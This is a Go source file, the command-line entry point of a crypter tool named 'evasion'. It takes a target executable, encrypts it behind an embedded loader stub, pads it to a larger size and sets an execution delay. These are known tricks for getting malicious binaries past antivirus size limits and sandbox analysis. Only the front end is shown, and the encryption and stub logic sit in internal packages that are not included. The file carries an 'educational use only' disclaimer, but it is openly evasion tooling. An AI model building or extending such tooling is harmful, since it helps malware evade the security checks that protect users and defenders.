// Command evasion encrypts a target binary, inflates its size and delays
// execution. The generated file starts with a dedicated stub (embedded at
// build time) followed by the encrypted target, padding and a trailer.
//
// Educational use only. Test inside an isolated virtual machine.
package main

import (
	"flag"
	"fmt"
	"os"

	"hiddenbytes/internal/hb"
	"hiddenbytes/internal/loader"
)

func main() {
	parseCLI()
}

func parseCLI() {
	fs := flag.NewFlagSet("evasion", flag.ExitOnError)
	encrypt := fs.String("encrypt", "", "Encrypt the target binary.")
	output := fs.String("output", "", "Specify the name of the encrypted binary file.")
	addSize := fs.Uint("add-size", 0, "Increase the binary size (e.g., 101 MB).")
	delay := fs.Uint("delay", 101, "Specify execution delay in seconds.")

	fs.Usage = func() {
		fmt.Fprintln(os.Stderr, "Evasion Program Usage:")
		fs.PrintDefaults()

	}
	_ = fs.Parse(os.Args[1:])

	if *encrypt == "" {
		fs.Usage()
		os.Exit(2)
	}

	target := *encrypt
	plain, err := os.ReadFile(target)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[ERROR] target binary: %v\n", err)
		os.Exit(1)
	}

	stub, err := loader.ForTarget(plain)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[ERROR] %v\n", err)
		os.Exit(1)
	}

	outPath := hb.ResolveOutput(target, *output)
	_, err = hb.BuildEncrypted(stub, plain, outPath, uint32(*delay), uint32(*addSize))
	if err != nil {
		fmt.Fprintf(os.Stderr, "[ERROR] encryption failed: %v\n", err)
		os.Exit(1)
	}

	fmt.Printf("Encryption is successful! Encrypted binary saved as %q.\n", outPath)
}
